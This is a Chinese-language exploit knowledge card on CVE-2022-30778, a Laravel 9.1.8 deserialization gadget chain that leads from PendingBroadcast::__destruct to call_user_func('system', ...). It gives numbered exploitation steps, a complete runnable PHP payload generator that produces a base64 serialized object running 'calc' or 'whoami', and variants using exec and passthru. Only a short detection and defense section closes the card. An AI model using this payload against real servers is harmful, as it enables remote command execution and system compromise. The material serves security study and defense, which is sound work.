---
id: web-php-deserialization-laravel918-pendingbroadcast-queue-dispatcher-call-user-func-rce
title: Laravel 9.1.8 POP 链：PendingBroadcast::__destruct 经 Bus Dispatcher 的 dispatchToQueue 调 call_user_func 命令执行（CVE-2022-30778）
type: scenario
domain: web
path: web/php/deserialization
technique: laravel918-pendingbroadcast-queue-dispatcher-call-user-func-rce
aliases:
- Laravel 9.1.8 反序列化 RCE
- CVE-2022-30778
- PendingBroadcast __destruct
- Bus Dispatcher dispatchToQueue
- queueResolver call_user_func
- BroadcastEvent connection
tags:
- php
- laravel
- deserialization
- pop-chain
- destruct
- call-user-func
- rce
- gadget
cve:
- CVE-2022-30778
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
affected_versions: Laravel 9.1.8
verification:
  verified_by: verifier-V825
  verified_at: '2026-11-15T17:37:24+08:00'
  notes: 已对照原文 content.md 与全部18图核对：img01 为 CVE-2022-30778 NVD 描述（PendingBroadcast.php + dispatch($command)）；img02 PendingBroadcast::__destruct 调 events->dispatch(event)；img03/04 Bus Dispatcher 的 queueResolver 与 dispatch→dispatchToQueue；img05 dispatchToQueue 中 call_user_func(queueResolver, connection)；img06 实际栈 RuntimeException 且计算器弹出，证明 call_user_func 先执行。卡片 PendingBroadcast→Bus Dispatcher→dispatchToQueue→call_user_func、BroadcastEvent.connection 载命令、CVE 归属均与原文/图一致。未验证点：未本机复跑 PoC（原文环境 PHP8.0.2/Laravel9.1.2 栈）。
---

## 一句话结论

Laravel 9.1.8 存在完整 POP 链：`Illuminate\Broadcasting\PendingBroadcast::__destruct()` 执行 `$this->events->dispatch($this->event)`，若 `events` 为 `Illuminate\Bus\Dispatcher`、`event` 为实现 `ShouldQueue` 且带可控 `connection` 属性的对象，则进入 `dispatchToQueue()` 的 `call_user_func($this->queueResolver, $connection)`，把 `queueResolver` 设为 `system`、`connection` 设为命令即可执行任意系统命令（CVE-2022-30778）。

## 原理

- **入口**：`PendingBroadcast::__destruct()` 中执行 `$this->events->dispatch($this->event)`，`$this->events` 与 `$this->event` 都是 protected 属性，反序列化时完全可控。
- **转发**：把 `events` 设为 `Illuminate\Bus\Dispatcher` 实例（它实现 `QueueingDispatcher` 接口，属性 `queueResolver` 可控），其 `dispatch($command)` 先判断 `$this->queueResolver && $this->commandShouldBeQueued($command)`；`commandShouldBeQueued` 只检查 `$command instanceof ShouldQueue`，为真则走 `dispatchToQueue($command)`。
- **sink**：`dispatchToQueue()` 中 `$connection = $command->connection ?? null;` 后执行 `$queue = call_user_func($this->queueResolver, $connection);`。`queueResolver` 是构造函数里的“队列解析回调”，反序列化时可直接改成字符串函数名 `system`；`connection` 来自命令对象的同名属性，把它设为命令即等价于 `system(<命令>)`。`call_user_func` 在回调执行后才检查返回值是否实现 `Queue` 接口并抛 `RuntimeException`，此时命令已经执行完毕，异常不影响利用。
- **为什么选择 BroadcastEvent**：`Illuminate\Broadcasting\BroadcastEvent` 声明 `implements ShouldQueue`，满足 `commandShouldBeQueued` 判断，同时其 `connection` 是可由序列化数据写入的属性，正好充当命令参数载体。

## 触发条件

- 应用使用 Laravel 9.1.8（`laravel/framework`）且存在对攻击者可控数据调用 `unserialize()` 的入口（原文演示入口为 GET 参数经 `base64_decode` 后反序列化）。
- `Illuminate\Broadcasting\PendingBroadcast`、`Illuminate\Bus\Dispatcher`、`Illuminate\Broadcasting\BroadcastEvent` 等类可被自动加载，且入口未用 `allowed_classes` 白名单限制。
- 目标 PHP 版本能接受动态属性 `connection`（原文环境 PHP 8.0.2）。

## 利用步骤

1. 确认目标 Laravel 版本为 9.1.8 且存在反序列化入口。
2. 构造对象图：`PendingBroadcast(events=Bus\Dispatcher(queueResolver='system'), event=BroadcastEvent(connection='whoami'))`。
3. `serialize()` 后按入口编码要求处理（原文入口为 base64），作为参数提交。
4. `unserialize` 返回、脚本结束对象析构时触发 `__destruct → dispatch → dispatchToQueue → call_user_func('system', 'whoami')`，命令执行。

## PoC

原文字段名按实际可见性（protected 属性序列化为 `\0*\0name`）生成，PHP 8.0/8.1 可直接运行：

```php
<?php
namespace Illuminate\Contracts\Queue {
    interface ShouldQueue {}
}
namespace Illuminate\Bus {
    class Dispatcher {
        protected $container;
        protected $pipeline;
        protected $pipes = [];
        protected $handlers = [];
        protected $queueResolver;
        function __construct() { $this->queueResolver = "system"; }
    }
}
namespace Illuminate\Broadcasting {
    use Illuminate\Contracts\Queue\ShouldQueue;
    class BroadcastEvent implements ShouldQueue {
        function __construct() {}
    }
    class PendingBroadcast {
        protected $events;
        protected $event;
        function __construct() {
            $this->event = new BroadcastEvent();
            $this->event->connection = "calc";   // 要执行的命令
            $this->events = new \Illuminate\Bus\Dispatcher();
        }
    }
}
namespace {
    echo base64_encode(serialize(new \Illuminate\Broadcasting\PendingBroadcast()));
}
```

原文将输出作为 `vuln` 参数请求演示路由（路由中 `unserialize(base64_decode($_GET['vuln']))`），成功弹出计算器。

## 变体与关联

- `queueResolver` 可换成任意函数名字符串（`system`、`exec`、`passthru` 等），`connection` 即该函数的第一个参数；若目标是闭包/数组回调结构，可换用可序列化的 callable。
- `event` 不必是 `BroadcastEvent`：任何 `instanceof ShouldQueue` 且 `connection` 属性可写（或可动态赋值）的类都能作为命令载体，原文选择 `BroadcastEvent` 是因为 Laravel 自带且满足条件。
- 同一入口类 `PendingBroadcast` 还出现在其它链中（如 `events=Faker\Generator` 触发 `__call` 的 `call_user_func_array` RCE 链），可对比 [[web-php-deserialization-laravel54-pendingbroadcast-faker-wakeup-reference-bypass]]。
- 关联：[[web-php-deserialization-laravel918-guzzle-filecookiejar-save-file-write]]（同版本另一条 POP 链，CVE-2022-30779）。

## 检测与防御

- 禁止对用户输入调用 `unserialize()`，改用 JSON；必须反序列化时用 `allowed_classes` 白名单，封禁 `PendingBroadcast`、`Illuminate\Bus\Dispatcher`、`BroadcastEvent` 等 gadget 类。
- 审计：搜索入口处 `unserialize`，以及 `__destruct` 中 `->dispatch(`、`dispatchToQueue` 的 `call_user_func($this->queueResolver, ...)` 组合。
- 检测：请求参数出现 `O:` 序列化结构或 base64 后含 `Illuminate\Broadcasting\PendingBroadcast`、`Illuminate\Bus\Dispatcher`、`queueResolver` 字样；进程出现 `system` 调用的异常命令行。
- 加固：升级 `laravel/framework` 至修复版本；WAF 拦截序列化对象串与 `call_user_func` 相关 gadget 特征。
